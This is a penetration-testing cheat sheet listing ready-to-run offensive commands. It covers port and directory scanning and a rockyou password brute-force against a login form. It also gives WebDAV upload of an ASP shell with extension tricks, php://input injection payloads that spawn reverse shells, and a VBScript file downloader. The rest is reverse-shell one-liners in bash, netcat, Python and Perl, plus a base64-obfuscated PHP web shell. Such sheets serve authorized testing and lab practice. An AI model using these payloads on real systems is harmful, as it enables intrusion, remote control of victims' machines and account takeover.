# Welcome to the Penetration Testing CheatSheet

***

## GENERAL



#### * Nmap Scanning

***

##### Fast results with version:

`nmap -sV --max-retries 1 --min-rate 5000 target -p-`

##### Fast results with version and run default vuln scripts:

`nmap -sV -sC --max-retries 1 --min-rate 5000 target -p-`

#### * Directory Traversal

***

##### GoBuster Basic
 
`gobuster -u http://target -w /usr/share/wordlists/dirb/big.txt -t 200`

##### GoBuster No Certificate Check, SSL 

`gobuster -u https://target -w /usr/share/wordlists/dirb/big.txt -t 200 -k`

##### WFUZZ Basic

`wfuzz -c -z file,/usr/share/wordlists/wfuzz/general/big.txt --hc 404,403 -u http://target/FUZZ`

##### ffuf Basic 

`ffuf -w /usr/share/wordlists/dirb/big.txt -u https://target/FUZZ`

##### ffuf Get Fuzzing

`ffuf -w /path/to/paramnames.txt -u https://target/script.php?FUZZ=test_value -fs 4242`

##### ffuf Password POST request Fuzzing , ignore results that are 401 error code

`ffuf -w /usr/share/wordlists/rockyou.txt -X POST -d "username=admin\&password=FUZZ" https://target/login.php -fc 401`

#### * Web Tools

***

##### Nikto Basic

`nikto -h http://target`

##### Cadaver Basic ( WebDav Client ) 

`cadaver target`

##### Cadaver Basic upload ( WebDav Client ) 

1. `cadaver target `
2.`put local_path_to_file eg . put /root/Desktop/shell.asp`
3. `if .asp is not allowed to be uploaded, try .txt and then type cp shell.txt shell.asp OR cp shell.txt shell.asp;.txt`

##### Kadimus ( when using php://input ) 

`./kadimus -u https://target/section.php?page=php://input%00 -C \ '<?php echo shell_exec("bash -i >& /dev/tcp/1.1.1.1/4444 0>&1 2>&1"); ?>' -T input`

##### Curl ( when using php://input )

`curl -s --data "<? echo shell_exec('bash -i >& /dev/tcp/10.1.1.1/443 0>&1');?>" "http://target/admin.php?path=php://input%00"`

#### * File Transfers

***

##### In Windows Environment

###### In reverse shell
`echo strUrl = WScript.Arguments.Item(0) > wget.vbs &nbsp;`

`echo StrFile = WScript.Arguments.Item(1) >> wget.vbs &nbsp;`

`echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs &nbsp;`

`echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs &nbsp;`

`echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs &nbsp;`

`echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs &nbsp;`

`echo Dim http,varByteArray,strData,strBuffer,lngCounter,fs,ts >> wget.vbs &nbsp;`

`echo Err.Clear >> wget.vbs &nbsp;`

`echo Set http = Nothing >> wget.vbs &nbsp;`

`echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs &nbsp;`

`echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs &nbsp;`

`echo If http Is Nothing Then Set http = CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs &nbsp;`

`echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs &nbsp;`

`echo http.Open "GET",strURL,False >> wget.vbs &nbsp;`

`echo http.Send >> wget.vbs &nbsp;`

`echo varByteArray = http.ResponseBody >> wget.vbs &nbsp;`

`echo Set http = Nothing >> wget.vbs &nbsp;`

`echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs &nbsp;`

`echo Set ts = fs.CreateTextFile(StrFile,True) >> wget.vbs &nbsp;`

`echo strData = "" >> wget.vbs &nbsp;`

`echo strBuffer = "" >> wget.vbs &nbsp;`

`echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs &nbsp;`

`echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1,1))) >> wget.vbs &nbsp;`

`echo Next >> wget.vbs &nbsp;`

`echo ts.Close >> wget.vbs &nbsp;`

###### Execute
`cscript wget.vbs http://10.1.1.1/file.exe file.exe`

##### In Linux Environment

`wget http://target/file.exe`

nano/vi the file and copy paste in.

#### * Interactive Shell
***

**_Enter while in reverse shell_**

`python -c 'import pty; pty.spawn("/bin/bash")'`

`Ctrl-Z`

**_In Kali_ **&nbsp;

`stty raw -echo &nbsp;`

`fg &nbsp;`

**_In reverse shell_** &nbsp;

`reset &nbsp;`

`export SHELL=bash &nbsp;`

`export TERM=xterm-256color &nbsp;`

`stty rows <num> columns <cols> &nbsp;`

#### * Reverse Shells
***

**Bash shell**

`bash -i >& /dev/tcp/10.10.10.10/4443 0>&1`

**Netcat without -e flag**

`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.10.10 4443 >/tmp/f`

**Netcat Linux**

`nc -e /bin/sh 10.10.10.10 4443`

**Netcat Windows**

`nc -e cmd.exe 10.10.10.10 4443`

**Python**

`python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.10.10",4443));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'`

**Perl**

`perl -e 'use Socket;$i="10.10.10.10";$p=4443;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`

**PHP  Perl Base64 Encoded Web Shell**

`<?php $i=base64_decode("cGVybCAtZSAndXNlIFNvY2tldDskaT0iMTAuMTEuMC4xNjkiOyRwPTQ0Mztzb2NrZXQoUyxQRl9JTkVULFNPQ0tfU1RSRUFNLGdldHByb3RvYnluYW1lKCJ0Y3AiKSk7aWYoY29ubmVjdChTLHNvY2thZGRyX2luKCRwLGluZXRfYXRvbigkaSkpKSl7b3BlbihTVERJTiwiPiZTIik7b3BlbihTVERPVVQsIj4mUyIpO29wZW4oU1RERVJSLCI+JlMiKTtleGVjKCIvYmluL3NoIC1pIik7fTsn==");echo system($i);?>`

